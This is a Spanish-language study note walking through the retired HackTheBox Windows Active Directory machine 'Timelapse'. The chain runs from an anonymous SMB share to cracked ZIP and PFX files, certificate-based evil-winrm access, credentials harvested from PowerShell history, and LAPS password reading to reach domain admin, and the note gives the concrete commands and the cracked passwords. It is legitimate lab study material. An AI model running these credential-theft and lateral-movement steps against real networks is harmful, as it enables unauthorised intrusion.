---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Timelapse"
formato: máquina
leido: 
aliases:
  - HTB Timelapse
  - Timelapse
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-timelapse

## De qué va

Máquina **Timelapse** de HackTheBox (Windows, AD, Fácil, retirada). Cadena **SMB → DA**: un share anónimo filtra un ZIP con un **PFX**, el certificado da **WinRM sobre SSL**, el history filtra una cred, y el root es **LAPS**.

## Cadena en una línea

SMB anónimo → share `Shares` → `winrm_backup.zip` (`zip2john` → `supremelegacy`) → `legacyy_dev_auth.pfx` (`pfx2john` → `thuglegacy`) → extraigo cert+key → **WinRM sobre SSL** (5986) con auth por certificado → `legacyy` → **PowerShell history** filtra `svc_deploy` → `svc_deploy` está en **LAPS_Readers** → leo la pass de LAPS del `Administrator` local del DC → `evil-winrm` → `SYSTEM`.

## Foothold — PFX desde SMB → WinRM cert auth

> **Técnica:** [[SMB - matriz de referencia]] · [[Cracking offline - matriz de referencia]] (zip2john/pfx2john) · [[Autenticación por certificado - WinRM sobre SSL]]
>
> 1. `smbclient -L` → share `Shares` anónimo; en `Dev` hay `winrm_backup.zip`. `zip2john` + rockyou → `supremelegacy`.
> 2. Dentro, `legacyy_dev_auth.pfx` (protegido). `pfx2john` + rockyou → `thuglegacy`. Extraigo con `openssl pkcs12`: `key.pem` + `cert.pem`.
> 3. El 5986 (**WinRM/SSL**) acepta auth por certificado: `evil-winrm -c cert.pem -k key.pem -S`.
> 4. **Confirma:** shell `legacyy`; `user.txt`.

^foothold

## Lateral — PowerShell history

> **Técnica:** [[Búsqueda de credenciales en Windows - matriz de referencia]] (PS history)
>
> 1. `type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` → creds de `svc_deploy`.
> 2. **Confirma:** `evil-winrm -u svc_deploy -p '...' -S`.

^lateral

## Root — LAPS

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[LAPS - lectura de contraseña de admin local]]
>
> 1. `net user svc_deploy` → grupo **LAPS_Readers**. LAPS gestiona/rota la pass del admin local de máquinas del dominio; ese grupo puede **leerla**.
> 2. `Get-AdmPwdPassword -ComputerName dc01` (o `Get-LAPSPasswords.ps1`) → pass del `Administrator` del DC.
> 3. **Confirma:** `evil-winrm -u administrator -p '<laps>' -S` → `SYSTEM`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Autenticación por certificado - WinRM sobre SSL]] · [[LAPS - lectura de contraseña de admin local]] · [[Búsqueda de credenciales en Windows - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-timelapse`)
- [ ] Candidato a zettel: **WinRM sobre SSL con auth por certificado** (PFX crackeado → cert.pem/key.pem → `evil-winrm -c -k -S`). Enlace naranja arriba.
- [ ] Candidato a zettel: **LAPS_Readers → lectura de pass de admin local** (`Get-AdmPwdPassword`). Enlace naranja arriba.

## Notas

Box de credenciales en cadena: **ZIP → PFX → cert → history → LAPS**, cada eslabón descubre el siguiente. Dos técnicas transferibles poco vistas: WinRM autenticado por **certificado** (cuando el 5986 está abierto y tenés un PFX) y **LAPS** como privesc legítimo — si estás en el grupo lector, la pass del admin local es una consulta LDAP.
